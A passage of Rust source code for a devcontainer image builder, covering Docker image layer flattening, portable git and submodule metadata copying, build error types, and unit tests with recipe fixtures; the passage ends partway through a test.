    let mut fields = line.split_whitespace();
    match (fields.next(), fields.next(), fields.next()) {
        (Some("160000"), Some("commit"), Some(commit)) => Ok(Some(commit.to_string())),
        _ => Ok(None),
    }
}

fn git_commit_exists(repo_root: &Path, commit: &str) -> Result<bool, DockerBuildError> {
    let output = hardened_git_command()
        .arg("-C")
        .arg(repo_root)
        .args(["cat-file", "-e", &format!("{commit}^{{commit}}")])
        .reliable_output()
        .map_err(|e| DockerBuildError::Io {
            message: format!("run git cat-file for {}: {e}", repo_root.display()),
        })?;
    Ok(output.status.success())
}

const FLATTEN_LAYER_THRESHOLD: usize = 120;

#[derive(Debug, serde::Deserialize)]
#[serde(rename_all = "PascalCase")]
struct DockerImageInspect {
    config: DockerImageConfig,
    #[serde(rename = "RootFS")]
    root_fs: DockerRootFs,
}

#[derive(Debug, Default, serde::Deserialize)]
#[serde(rename_all = "PascalCase")]
struct DockerImageConfig {
    #[serde(default, deserialize_with = "deserialize_null_default")]
    env: Vec<String>,
    #[serde(default, deserialize_with = "deserialize_null_default")]
    user: String,
    #[serde(default, deserialize_with = "deserialize_null_default")]
    working_dir: String,
    #[serde(default, deserialize_with = "deserialize_null_default")]
    entrypoint: Option<Vec<String>>,
    #[serde(default, deserialize_with = "deserialize_null_default")]
    cmd: Option<Vec<String>>,
    #[serde(default, deserialize_with = "deserialize_null_default")]
    labels: BTreeMap<String, String>,
}

#[derive(Debug, Default, serde::Deserialize)]
#[serde(rename_all = "PascalCase")]
struct DockerRootFs {
    #[serde(default, deserialize_with = "deserialize_null_default")]
    layers: Vec<String>,
}

fn deserialize_null_default<'de, D, T>(deserializer: D) -> Result<T, D::Error>
where
    D: serde::Deserializer<'de>,
    T: serde::Deserialize<'de> + Default,
{
    Ok(<Option<T> as serde::Deserialize>::deserialize(deserializer)?.unwrap_or_default())
}

fn flatten_image_if_layer_chain_is_deep(
    runtime_bin: &str,
    image_tag: &str,
) -> Result<(), DockerBuildError> {
    let inspect = inspect_docker_image(runtime_bin, image_tag)?;
    let layer_count = inspect.root_fs.layers.len();
    if layer_count < FLATTEN_LAYER_THRESHOLD {
        return Ok(());
    }

    tracing::warn!(
        image = image_tag,
        layers = layer_count,
        threshold = FLATTEN_LAYER_THRESHOLD,
        "flattening devcontainer image to avoid Docker overlay max-depth failures"
    );

    let nonce = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_nanos())
        .unwrap_or_default();
    let container_name = format!("ah-flatten-{}-{nonce}", std::process::id());
    run_docker_ok(
        runtime_bin,
        &["create", "--name", &container_name, image_tag],
        image_tag,
    )?;

    let flatten_result =
        flatten_container_to_image(runtime_bin, &container_name, image_tag, &inspect.config);
    let _ = Command::new(runtime_bin).args(["rm", "-f", &container_name]).reliable_output();
    flatten_result
}

fn inspect_docker_image(
    runtime_bin: &str,
    image_tag: &str,
) -> Result<DockerImageInspect, DockerBuildError> {
    let output = Command::new(runtime_bin)
        .args(["image", "inspect", image_tag])
        .reliable_output()
        .map_err(|error| DockerBuildError::FlattenFailed {
            image_tag: image_tag.to_string(),
            message: format!("spawn image inspect: {error}"),
        })?;
    if !output.status.success() {
        return Err(DockerBuildError::FlattenFailed {
            image_tag: image_tag.to_string(),
            message: format!(
                "image inspect failed: {}",
                String::from_utf8_lossy(&output.stderr)
            ),
        });
    }
    let mut parsed: Vec<DockerImageInspect> =
        serde_json::from_slice(&output.stdout).map_err(|error| {
            DockerBuildError::FlattenFailed {
                image_tag: image_tag.to_string(),
                message: format!("parse image inspect JSON: {error}"),
            }
        })?;
    parsed.pop().ok_or_else(|| DockerBuildError::FlattenFailed {
        image_tag: image_tag.to_string(),
        message: "image inspect returned no records".to_string(),
    })
}

fn flatten_container_to_image(
    runtime_bin: &str,
    container_name: &str,
    image_tag: &str,
    config: &DockerImageConfig,
) -> Result<(), DockerBuildError> {
    let mut export = Command::new(runtime_bin)
        .args(["export", container_name])
        .stdout(Stdio::piped())
        .spawn()
        .map_err(|error| DockerBuildError::FlattenFailed {
            image_tag: image_tag.to_string(),
            message: format!("spawn export: {error}"),
        })?;
    let export_stdout = export.stdout.take().ok_or_else(|| DockerBuildError::FlattenFailed {
        image_tag: image_tag.to_string(),
        message: "export stdout pipe was unavailable".to_string(),
    })?;

    let mut import_args = vec!["import".to_string()];
    for change in docker_import_changes(config) {
        import_args.push("--change".to_string());
        import_args.push(change);
    }
    import_args.push("-".to_string());
    import_args.push(image_tag.to_string());

    let import_output = Command::new(runtime_bin)
        .args(&import_args)
        .stdin(Stdio::from(export_stdout))
        .reliable_output()
        .map_err(|error| DockerBuildError::FlattenFailed {
            image_tag: image_tag.to_string(),
            message: format!("spawn import: {error}"),
        })?;
    let export_status = export.wait().map_err(|error| DockerBuildError::FlattenFailed {
        image_tag: image_tag.to_string(),
        message: format!("wait for export: {error}"),
    })?;

    if !import_output.status.success() {
        return Err(DockerBuildError::FlattenFailed {
            image_tag: image_tag.to_string(),
            message: format!(
                "import failed: {}{}",
                String::from_utf8_lossy(&import_output.stderr),
                String::from_utf8_lossy(&import_output.stdout)
            ),
        });
    }
    if !export_status.success() {
        return Err(DockerBuildError::FlattenFailed {
            image_tag: image_tag.to_string(),
            message: format!("export failed with status {export_status}"),
        });
    }
    Ok(())
}

fn run_docker_ok(
    runtime_bin: &str,
    args: &[&str],
    image_tag: &str,
) -> Result<(), DockerBuildError> {
    let output = Command::new(runtime_bin).args(args).reliable_output().map_err(|error| {
        DockerBuildError::FlattenFailed {
            image_tag: image_tag.to_string(),
            message: format!("spawn {args:?}: {error}"),
        }
    })?;
    if output.status.success() {
        Ok(())
    } else {
        Err(DockerBuildError::FlattenFailed {
            image_tag: image_tag.to_string(),
            message: format!(
                "{args:?} failed: {}",
                String::from_utf8_lossy(&output.stderr)
            ),
        })
    }
}

fn docker_import_changes(config: &DockerImageConfig) -> Vec<String> {
    let mut changes = Vec::new();
    for env in &config.env {
        changes.push(docker_env_change(env));
    }
    for (key, value) in &config.labels {
        changes.push(format!("LABEL {key}={}", dockerfile_quote(value)));
    }
    if !config.user.is_empty() {
        changes.push(format!("USER {}", config.user));
    }
    if !config.working_dir.is_empty() {
        changes.push(format!("WORKDIR {}", config.working_dir));
    }
    if let Some(entrypoint) = &config.entrypoint {
        changes.push(format!(
            "ENTRYPOINT {}",
            serde_json::to_string(entrypoint).unwrap_or_else(|_| "[]".to_string())
        ));
    }
    if let Some(cmd) = &config.cmd {
        changes.push(format!(
            "CMD {}",
            serde_json::to_string(cmd).unwrap_or_else(|_| "[]".to_string())
        ));
    }
    changes
}

fn docker_env_change(env: &str) -> String {
    if let Some((key, value)) = env.split_once('=') {
        let value = if key == "PATH" {
            docker_path_prefer_usr_local_bin(value)
        } else {
            value.to_string()
        };
        format!("ENV {key}={}", dockerfile_quote(&value))
    } else {
        format!("ENV {}", dockerfile_quote(env))
    }
}

fn docker_path_prefer_usr_local_bin(value: &str) -> String {
    const USR_LOCAL_BIN: &str = "/usr/local/bin";
    let mut entries: Vec<&str> = value.split(':').collect();
    if !entries.contains(&USR_LOCAL_BIN) || entries.first() == Some(&USR_LOCAL_BIN) {
        return value.to_string();
    }

    entries.retain(|entry| *entry != USR_LOCAL_BIN);
    let mut ordered = Vec::with_capacity(entries.len() + 1);
    ordered.push(USR_LOCAL_BIN);
    ordered.extend(entries);
    ordered.join(":")
}

fn dockerfile_quote(value: &str) -> String {
    serde_json::to_string(value).unwrap_or_else(|_| "\"\"".to_string())
}

fn copy_dir_recursive(src: &Path, dst: &Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dst)?;
    for entry in std::fs::read_dir(src)? {
        let entry = entry?;
        let ty = entry.file_type()?;
        let from = entry.path();
        let to = dst.join(entry.file_name());
        if is_precomputed_dirty_patch_path(&from) {
            continue;
        }
        if ty.is_dir() {
            copy_dir_recursive(&from, &to)?;
        } else if ty.is_symlink() {
            #[cfg(unix)]
            {
                let target = std::fs::read_link(&from)?;
                std::os::unix::fs::symlink(target, &to)?;
            }
            #[cfg(not(unix))]
            std::fs::copy(&from, &to).map(|_| ())?;
        } else {
            std::fs::copy(&from, &to)?;
            // Preserve executable bit on Unix.
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt;
                let perm = entry.metadata()?.permissions();
                let mode = perm.mode();
                let mut new_perm = std::fs::metadata(&to)?.permissions();
                new_perm.set_mode(mode);
                std::fs::set_permissions(&to, new_perm)?;
            }
        }
    }
    Ok(())
}

/// Refuse a `.git` link, or a `gitdir:` file, whose target lies outside the
/// checkout of `recipe_root`.
fn refuse_git_metadata_outside(recipe_root: &Path, git: &Path) -> Result<(), DockerBuildError> {
    let refuse = |why: String| DockerBuildError::Io {
        message: format!("refused to copy git metadata {git:?}: {why}"),
    };
    let checkout = crate::outside::checkout_root(recipe_root).map_err(|e| refuse(e.to_string()))?;
    let meta = std::fs::symlink_metadata(git).map_err(|e| refuse(e.to_string()))?;
    let target = if meta.is_file() {
        let text = std::fs::read_to_string(git).map_err(|e| refuse(e.to_string()))?;
        match text.strip_prefix("gitdir:") {
            Some(dir) => git.parent().unwrap_or(git).join(dir.trim()),
            None => return Ok(()),
        }
    } else {
        git.to_path_buf()
    };
    let real = std::fs::canonicalize(&target).unwrap_or(crate::outside::normalize(&target));
    if real.starts_with(&checkout) {
        Ok(())
    } else {
        Err(refuse(format!(
            "it leads outside the checkout, to {real:?}"
        )))
    }
}

fn copy_git_metadata(src: &Path, dst: &Path) -> std::io::Result<()> {
    if let Some(git_dir) = resolve_git_dir_with_git(src)? {
        return copy_git_metadata_target(&git_dir, dst);
    }

    let meta = std::fs::symlink_metadata(src)?;
    if meta.file_type().is_symlink() {
        return copy_git_metadata_target(&src.canonicalize()?, dst);
    }
    if meta.is_dir() {
        return copy_git_metadata_target(src, dst);
    }
    if meta.is_file() {
        let content = std::fs::read_to_string(src)?;
        if let Some(gitdir) = content.strip_prefix("gitdir:") {
            let base = src.parent().unwrap_or_else(|| Path::new("."));
            return copy_git_metadata_target(&base.join(gitdir.trim()).canonicalize()?, dst);
        }
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::copy(src, dst)?;
        return Ok(());
    }
    Err(std::io::Error::new(
        std::io::ErrorKind::InvalidInput,
        format!("unsupported .git metadata type at {}", src.display()),
    ))
}

fn resolve_git_dir_with_git(src: &Path) -> std::io::Result<Option<PathBuf>> {
    let Some(worktree) = src.parent() else {
        return Ok(None);
    };
    let output = hardened_git_command()
        .args(["rev-parse", "--absolute-git-dir"])
        .current_dir(worktree)
        .reliable_output();
    let output = match output {
        Ok(output) => output,
        Err(error) if error.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(error) => return Err(error),
    };
    if !output.status.success() {
        return Ok(None);
    }
    let stdout = String::from_utf8_lossy(&output.stdout);
    let path = stdout.trim();
    if path.is_empty() {
        return Ok(None);
    }
    Ok(Some(PathBuf::from(path)))
}

fn normalize_submodule_gitdirs(context_dir: &Path) -> std::io::Result<()> {
    let gitmodules = context_dir.join(".gitmodules");
    if !gitmodules.is_file() {
        return Ok(());
    }
    let content = std::fs::read_to_string(&gitmodules)?;
    for submodule_path in parse_gitmodules_paths(&content) {
        let worktree_git = context_dir.join(&submodule_path).join(".git");
        let module_git = context_dir.join(".git").join("modules").join(&submodule_path);
        if !worktree_git.is_file() || !module_git.is_dir() {
            continue;
        }
        let relative_gitdir = relative_gitdir_from_submodule(&submodule_path);
        std::fs::write(
            worktree_git,
            format!("gitdir: {}\n", relative_gitdir.display()),
        )?;
        rewrite_submodule_worktree_config(&module_git, &submodule_path)?;
    }
    Ok(())
}

fn parse_gitmodules_paths(content: &str) -> Vec<PathBuf> {
    content
        .lines()
        .filter_map(|line| {
            let (key, value) = line.trim().split_once('=')?;
            if key.trim() == "path" {
                Some(PathBuf::from(value.trim()))
            } else {
                None
            }
        })
        .collect()
}

fn relative_gitdir_from_submodule(submodule_path: &Path) -> PathBuf {
    let depth = submodule_path.components().count();
    let mut relative = PathBuf::new();
    for _ in 0..depth {
        relative.push("..");
    }
    relative.push(".git");
    relative.push("modules");
    relative.push(submodule_path);
    relative
}

fn rewrite_submodule_worktree_config(
    module_git: &Path,
    submodule_path: &Path,
) -> std::io::Result<()> {
    let config_path = module_git.join("config");
    if !config_path.is_file() {
        return Ok(());
    }
    let relative_worktree = relative_worktree_from_module(submodule_path);
    let content = std::fs::read_to_string(&config_path)?;
    let mut rewritten = String::with_capacity(content.len());
    for line in content.lines() {
        let trimmed = line.trim_start();
        if trimmed
            .split_once('=')
            .map(|(key, _)| key.trim() == "worktree")
            .unwrap_or(false)
        {
            let indent_len = line.len() - trimmed.len();
            rewritten.push_str(&line[..indent_len]);
            rewritten.push_str("worktree = ");
            rewritten.push_str(&relative_worktree.display().to_string());
            rewritten.push('\n');
        } else {
            rewritten.push_str(line);
            rewritten.push('\n');
        }
    }
    std::fs::write(config_path, rewritten)
}

fn relative_worktree_from_module(submodule_path: &Path) -> PathBuf {
    let depth = submodule_path.components().count() + 2;
    let mut relative = PathBuf::new();
    for _ in 0..depth {
        relative.push("..");
    }
    relative.push(submodule_path);
    relative
}

fn copy_git_metadata_target(src: &Path, dst: &Path) -> std::io::Result<()> {
    if src.is_dir() {
        copy_git_dir_portable(src, dst)?;
        inline_git_alternates(dst)
    } else if src.is_file() {
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::copy(src, dst)?;
        Ok(())
    } else {
        Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            format!("unsupported gitdir target at {}", src.display()),
        ))
    }
}

fn copy_git_dir_portable(src: &Path, dst: &Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dst)?;

    // Copy only the metadata a checked-out project image needs for normal
    // in-container Git operations. Host administrative state such as
    // `.git/worktrees`, reflogs, hooks, and transient merge/lock files is not
    // portable and can contain stale or unreadable paths from unrelated AH
    // sessions.
    const PORTABLE_TOP_LEVEL: &[&str] = &[
        "HEAD",
        "config",
        "description",
        "index",
        "info",
        "modules",
        "objects",
        "packed-refs",
        "refs",
        "shallow",
    ];

    for name in PORTABLE_TOP_LEVEL {
        let from = src.join(name);
        if !from.exists() {
            continue;
        }
        let to = dst.join(name);
        copy_entry_deref_symlinks(&from, &to).map_err(|error| {
            std::io::Error::new(
                error.kind(),
                format!("copy portable git metadata {}: {error}", from.display()),
            )
        })?;
    }

    Ok(())
}

fn inline_git_alternates(git_dir: &Path) -> std::io::Result<()> {
    loop {
        let mut alternates = Vec::new();
        collect_git_alternates(git_dir, &mut alternates)?;
        if alternates.is_empty() {
            return Ok(());
        }

        for alternates_file in alternates {
            let objects_dir = alternates_file
                .parent()
                .and_then(Path::parent)
                .ok_or_else(|| {
                    std::io::Error::new(
                        std::io::ErrorKind::InvalidInput,
                        format!("invalid alternates path {}", alternates_file.display()),
                    )
                })?
                .to_path_buf();
            let content = std::fs::read_to_string(&alternates_file)?;
            for line in content.lines() {
                let line = line.trim();
                if line.is_empty() || line.starts_with('#') {
                    continue;
                }
                let alternate = if Path::new(line).is_absolute() {
                    PathBuf::from(line)
                } else {
                    objects_dir.join(line)
                }
                .canonicalize()?;
                if alternate == objects_dir.canonicalize()? {
                    continue;
                }
                copy_dir_contents_deref_symlinks(&alternate, &objects_dir)?;
            }
            std::fs::remove_file(&alternates_file)?;
        }
    }
}

fn collect_git_alternates(dir: &Path, out: &mut Vec<PathBuf>) -> std::io::Result<()> {
    for entry in std::fs::read_dir(dir)? {
        let entry = entry?;
        let path = entry.path();
        let meta = std::fs::symlink_metadata(&path)?;
        if meta.is_dir() {
            collect_git_alternates(&path, out)?;
        } else if meta.is_file()
            && path.file_name().and_then(|n| n.to_str()) == Some("alternates")
            && path.parent().and_then(Path::file_name).and_then(|n| n.to_str()) == Some("info")
            && path
                .parent()
                .and_then(Path::parent)
                .and_then(Path::file_name)
                .and_then(|n| n.to_str())
                == Some("objects")
        {
            out.push(path);
        }
    }
    Ok(())
}

fn copy_dir_contents_deref_symlinks(src: &Path, dst: &Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dst)?;
    for entry in std::fs::read_dir(src)? {
        let entry = entry?;
        copy_entry_deref_symlinks(&entry.path(), &dst.join(entry.file_name()))?;
    }
    Ok(())
}

fn copy_entry_deref_symlinks(src: &Path, dst: &Path) -> std::io::Result<()> {
    let meta = std::fs::symlink_metadata(src)?;
    if meta.file_type().is_symlink() {
        return copy_entry_deref_symlinks(&src.canonicalize()?, dst);
    }
    if meta.is_dir() {
        return copy_dir_recursive_deref_symlinks(src, dst);
    }
    if meta.is_file() {
        if dst.exists() {
            return Ok(());
        }
        if let Some(parent) = dst.parent() {
            std::fs::create_dir_all(parent)?;
        }
        std::fs::copy(src, dst)?;
        return Ok(());
    }
    Err(std::io::Error::new(
        std::io::ErrorKind::InvalidInput,
        format!("unsupported path in git metadata at {}", src.display()),
    ))
}

fn copy_dir_recursive_deref_symlinks(src: &Path, dst: &Path) -> std::io::Result<()> {
    std::fs::create_dir_all(dst)?;
    for entry in std::fs::read_dir(src)? {
        let entry = entry?;
        copy_entry_deref_symlinks(&entry.path(), &dst.join(entry.file_name()))?;
    }
    Ok(())
}

/// Errors raised by the devcontainer dispatch path.
#[derive(thiserror::Error, Debug)]
pub enum DockerBuildError {
    /// The recipe failed schema validation.
    #[error("invalid recipe: {message}")]
    InvalidRecipe {
        /// Validation error text.
        message: String,
    },

    /// `build_devcontainer_image` was called against a recipe whose
    /// `base.kind` is not [`BaseKind::Devcontainer`].
    #[error("recipe is not a devcontainer recipe (base.kind != \"devcontainer\")")]
    WrongBaseKind,

    /// A stage's `script` file does not exist on disk.
    #[error("stage '{stage}': script not found at {path:?}")]
    ScriptMissing {
        /// Stage name.
        stage: String,
        /// Resolved script path.
        path: PathBuf,
    },

    /// Generic IO error while materialising the build context.
    #[error("io: {message}")]
    Io {
        /// Human-readable context for the underlying IO failure.
        message: String,
    },

    /// A local submodule checkout is present, but it cannot supply
    /// the commit recorded by the clean superproject. The generated
    /// devcontainer performs a clean clone from the staged source
    /// bundle, so failing early avoids a multi-gigabyte Docker
    /// context transfer followed by a late `git submodule update`
    /// error.
    #[error(
        "submodule '{path}' is checked out locally at {local_checkout:?}, but it does not contain clean superproject commit {commit}; fetch or sync the submodule before building the devcontainer recipe"
    )]
    SourceSubmoduleMissingCommit {
        /// Submodule path relative to the recipe root.
        path: PathBuf,
        /// Commit recorded by the clean superproject.
        commit: String,
        /// Local source checkout that was inspected.
        local_checkout: PathBuf,
    },

    /// The devcontainer image was built, but flattening the layer
    /// chain failed. Deep Nix-derived images can exceed Docker's
    /// overlay lowerdir depth once Layer-4 starting points add a few
    /// more layers, so this is treated as a build failure.
    #[error("flatten docker image '{image_tag}' failed: {message}")]
    FlattenFailed {
        /// Image tag being flattened.
        image_tag: String,
        /// Human-readable failure details.
        message: String,
    },

    /// `docker build` / `podman build` could not be spawned (binary
    /// missing? exec failed?). The bare "not on PATH" case is
    /// handled non-fatally — this is for actual exec failures.
    #[error("failed to spawn '{runtime}': {reason}")]
    SpawnFailed {
        /// Runtime binary that was attempted.
        runtime: String,
        /// Underlying error message.
        reason: String,
    },

    /// The container runtime returned non-zero from the build.
    #[error("docker build for '{image_tag}' failed (exit {exit_code}): {stderr}")]
    BuildFailed {
        /// Image tag that was being built.
        image_tag: String,
        /// Exit code reported by the runtime.
        exit_code: i32,
        /// Captured stderr.
        stderr: String,
    },
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use crate::schema::Recipe;
    use ah_process_output::ReliableOutput;
    use anyhow::Context as _;
    use std::any::Any;
    use std::fs::File;
    use std::panic::{AssertUnwindSafe, catch_unwind};

    fn run_logged_docker_test(name: &str, test: impl FnOnce(&mut File) -> anyhow::Result<()>) {
        let log_root = Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("../../target/test-logs/ah-vm-recipe/docker");
        std::fs::create_dir_all(&log_root).expect("create M68 Docker test log directory");
        let nonce = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .expect("system clock before Unix epoch")
            .as_nanos();
        let log_path = log_root.join(format!("{name}-{}-{nonce}.log", std::process::id()));
        let mut log = File::create(&log_path).expect("create M68 Docker test log");
        match catch_unwind(AssertUnwindSafe(|| test(&mut log))) {
            Ok(Ok(())) => {}
            Ok(Err(error)) => {
                writeln!(log, "failure={error:#}").ok();
                log.flush().ok();
                let bytes =
                    std::fs::metadata(&log_path).map(|metadata| metadata.len()).unwrap_or(0);
                panic!(
                    "{error:#}; full test log: {} ({bytes} bytes)",
                    log_path.display()
                );
            }
            Err(payload) => {
                let message = docker_panic_message(payload.as_ref()).to_string();
                writeln!(log, "panic={message}").ok();
                log.flush().ok();
                let bytes =
                    std::fs::metadata(&log_path).map(|metadata| metadata.len()).unwrap_or(0);
                panic!(
                    "{message}; full test log: {} ({bytes} bytes)",
                    log_path.display()
                );
            }
        }
    }

    fn docker_panic_message(payload: &(dyn Any + Send)) -> &str {
        payload
            .downcast_ref::<&str>()
            .copied()
            .or_else(|| payload.downcast_ref::<String>().map(String::as_str))
            .unwrap_or("non-string panic payload")
    }

    const SIMPLE_DC_RECIPE: &str = r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "install-curl"
script = "stages/install-curl.sh"
user = "root"

[output]
tags = ["latest"]
"#;

    const DC_RECIPE_WITH_SHARE: &str = r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "debian:12-slim"
family = "linux-debian-12"

[[stage]]
name = "bootstrap"
script = "stages/bootstrap.sh"
user = "agent"

[[stage.share]]
host = "."
tag = "workspaces"
mode = "ro"

[stage.env]
AH_PROJECT_SOURCE_ROOT = "/mnt/workspaces"
AH_PROJECT_BUILD_ROOT = "/home/agent/agent-harbor"
QUOTED_VALUE = "can't fail"

[output]
tags = ["latest"]
"#;

    fn flavored_dc_recipe(flavor: &str, family: &str, image: &str) -> String {
        format!(
            r#"
[recipe]
name = "demo-dc"
description = "demo"
output_image_pattern = "demo-dc"

[base]
kind = "devcontainer"
image = "{image}"
family = "{family}"
flavor = "{flavor}"

[[stage]]
name = "install-curl"
script = "stages/install-curl.sh"
user = "root"

[output]
tags = ["latest"]
"#
        )
    }

    fn write_file(p: &Path, content: &str) {
        if let Some(parent) = p.parent() {
            std::fs::create_dir_all(parent).unwrap();
        }
        std::fs::write(p, content).unwrap();
    }

    fn run_git(root: &Path, args: &[&str]) -> String {
        let output = Command::new("git")
            .arg("-C")
            .arg(root)
            .args(args)
            .reliable_output()
            .unwrap_or_else(|error| panic!("failed to run git {args:?}: {error}"));
        if !output.status.success() {
            let log = write_command_log("ah_vm_recipe_git_fixture", &output);
            panic!(
                "git {args:?} failed; full output written to {}",
                log.display()
            );
        }
        String::from_utf8(output.stdout).expect("git stdout is utf-8")
    }

    fn write_command_log(label: &str, output: &std::process::Output) -> PathBuf {
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .expect("clock after unix epoch")
            .as_nanos();
        let log_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("..")
            .join("target")
            .join("test-logs");
        std::fs::create_dir_all(&log_dir).expect("create test log dir");
        let log_path = log_dir.join(format!("{label}-{}-{now}.log", std::process::id()));
        let mut body = Vec::new();
        body.extend_from_slice(format!("status: {}\n\nstdout:\n", output.status).as_bytes());
        body.extend_from_slice(&output.stdout);
        body.extend_from_slice(b"\n\nstderr:\n");
        body.extend_from_slice(&output.stderr);
        std::fs::write(&log_path, body).expect("write test log");
        log_path
    }

    #[test]
    fn docker_import_changes_preserve_runtime_config() {
        let config = DockerImageConfig {
            env: vec![
                "PATH=/usr/local/bin:/bin:/usr/bin".to_string(),
                "NIX_SSL_CERT_FILE=/etc/ssl/cert.pem".to_string(),
                "NIX_CONFIG=experimental-features = nix-command flakes".to_string(),
            ],
            user: "agent".to_string(),
            working_dir: "/home/agent/agent-harbor".to_string(),
            entrypoint: Some(vec![
                "/sbin/tini".to_string(),
                "--".to_string(),
                "/entrypoint".to_string(),
            ]),
            cmd: Some(vec!["/bin/sh".to_string(), "-l".to_string()]),
            labels: BTreeMap::from([(
                "org.opencontainers.image.title".to_string(),
                "Agent Harbor".to_string(),
            )]),
        };

        let changes = docker_import_changes(&config);

        assert!(changes.contains(&"ENV PATH=\"/usr/local/bin:/bin:/usr/bin\"".to_string()));
        assert!(changes.contains(&"ENV NIX_SSL_CERT_FILE=\"/etc/ssl/cert.pem\"".to_string()));
        assert!(changes.contains(
            &"ENV NIX_CONFIG=\"experimental-features = nix-command flakes\"".to_string()
        ));
        assert!(
            changes.contains(&"LABEL org.opencontainers.image.title=\"Agent Harbor\"".to_string())
        );
        assert!(changes.contains(&"USER agent".to_string()));
        assert!(changes.contains(&"WORKDIR /home/agent/agent-harbor".to_string()));
        assert!(
            changes.contains(&"ENTRYPOINT [\"/sbin/tini\",\"--\",\"/entrypoint\"]".to_string())
        );
        assert!(changes.contains(&"CMD [\"/bin/sh\",\"-l\"]".to_string()));
    }

    #[test]
    fn docker_import_changes_reorders_usr_local_bin_before_system_bins() {
        let config = DockerImageConfig {
            env: vec![
                "PATH=/bin:/usr/bin:/usr/local/bin".to_string(),
                "CUSTOM_PATH=/bin:/usr/bin:/usr/local/bin".to_string(),
            ],
            ..DockerImageConfig::default()
        };

        let changes = docker_import_changes(&config);

        assert!(changes.contains(&"ENV PATH=\"/usr/local/bin:/bin:/usr/bin\"".to_string()));
        assert!(changes.contains(&"ENV CUSTOM_PATH=\"/bin:/usr/bin:/usr/local/bin\"".to_string()));
    }

    #[test]
    fn docker_image_inspect_parses_docker_rootfs_spelling() {
        let parsed: Vec<DockerImageInspect> = serde_json::from_str(
            r#"[{
              "Config": {
                "Env": ["NIX_CONFIG=experimental-features = nix-command flakes"],
                "User": "agent",
                "WorkingDir": "/home/agent/agent-harbor",
                "Entrypoint": ["/entrypoint"],
                "Cmd": ["/bin/sh", "-l"],
                "Labels": {}
              },
              "RootFS": {
                "Layers": ["sha256:aaa", "sha256:bbb"]
              }
            }]"#,
        )
        .expect("Docker inspect JSON should parse");

        assert_eq!(parsed[0].root_fs.layers.len(), 2);
        assert_eq!(
            parsed[0].config.env,
            vec!["NIX_CONFIG=experimental-features = nix-command flakes"]
        );
    }

    #[test]
    fn docker_image_inspect_accepts_nullable_config_fields() {
        let parsed: Vec<DockerImageInspect> = serde_json::from_str(
            r#"[{
              "Config": {
                "Env": null,
                "User": "",
                "WorkingDir": "/workspaces/demo",
                "Entrypoint": null,
                "Cmd": null,
                "Labels": null
              },
              "RootFS": {
                "Layers": null
              }
            }]"#,
        )
        .expect("Docker inspect JSON with nullable config fields should parse");

        assert!(parsed[0].config.env.is_empty());
        assert_eq!(parsed[0].config.working_dir, "/workspaces/demo");
        assert!(parsed[0].config.entrypoint.is_none());
        assert!(parsed[0].config.cmd.is_none());
        assert!(parsed[0].config.labels.is_empty());
        assert!(parsed[0].root_fs.layers.is_empty());
    }

    #[test]
    fn docker_build_argv_streams_plain_progress_for_docker_only() {
        let recipe = Recipe::from_str(DC_RECIPE_WITH_SHARE).unwrap();
        let mut build_args = HashMap::new();
        build_args.insert("EXTRA_ARG".to_string(), "extra-value".to_string());
        let labels = BTreeMap::from([(
            AGENT_HARBOR_CACHE_KEY_LABEL.to_string(),
            "cache-key-123".to_string(),
        )]);

        let docker_args = docker_build_argv(
            &recipe,
            "demo-dc:latest",
            Path::new("/tmp/ctx/Dockerfile"),
            Path::new("/tmp/ctx"),
            &DockerBuildOptions {
                runtime_bin: Some("/usr/bin/docker".to_string()),
                build_args,
                labels,
                no_cache: true,
                ..Default::default()
            },
        );

        assert_eq!(docker_args[0], "build");
        assert!(
            docker_args.contains(&"--progress=plain".to_string()),
            "Docker builds should stream plain progress through ah"
        );
        assert!(docker_args.contains(&"--no-cache".to_string()));
        assert!(docker_args.contains(&"EXTRA_ARG=extra-value".to_string()));
        assert!(docker_args.contains(&"--label".to_string()));
        assert!(
            docker_args.contains(&format!("{AGENT_HARBOR_CACHE_KEY_LABEL}=cache-key-123")),
            "devcontainer builds must stamp the Agent Harbor cache key label"
        );
        assert!(
            docker_args.contains(&"AH_PROJECT_BUILD_ROOT=/home/agent/agent-harbor".to_string())
        );
        assert_eq!(docker_args.last().map(String::as_str), Some("/tmp/ctx"));

        let podman_args = docker_build_argv(
            &recipe,
            "demo-dc:latest",
            Path::new("/tmp/ctx/Dockerfile"),
            Path::new("/tmp/ctx"),
            &DockerBuildOptions {
                runtime_bin: Some("podman".to_string()),
                ..Default::default()
            },
        );
        assert!(
            !podman_args.contains(&"--progress=plain".to_string()),
            "do not assume every OCI runtime accepts Docker's progress flag"
        );
    }

    #[test]
    fn cache_key_image_reference_selection_prefers_expected_tag() {
        let raw = "\
other-repo:old
demo-dc:<none>
demo-dc:startingpoint-abc123
";
        let selected =
            select_devcontainer_cache_image_reference(raw, Some("demo-dc:startingpoint-abc123"));
        assert_eq!(selected.as_deref(), Some("demo-dc:startingpoint-abc123"));

        let fallback = select_devcontainer_cache_image_reference(raw, Some("missing:tag"));
        assert_eq!(
            fallback.as_deref(),
            Some("other-repo:old"),
            "a valid labeled image should still be reusable when the preferred tag was retagged"
        );
    }

    #[test]
    fn runtime_build_failure_text_preserves_stdout_and_stderr() {
        let output = RuntimeBuildOutput {
            exit_success: false,
            exit_code: 42,
            stdout: b"stdout detail\n".to_vec(),
            stderr: b"stderr detail".to_vec(),
        };

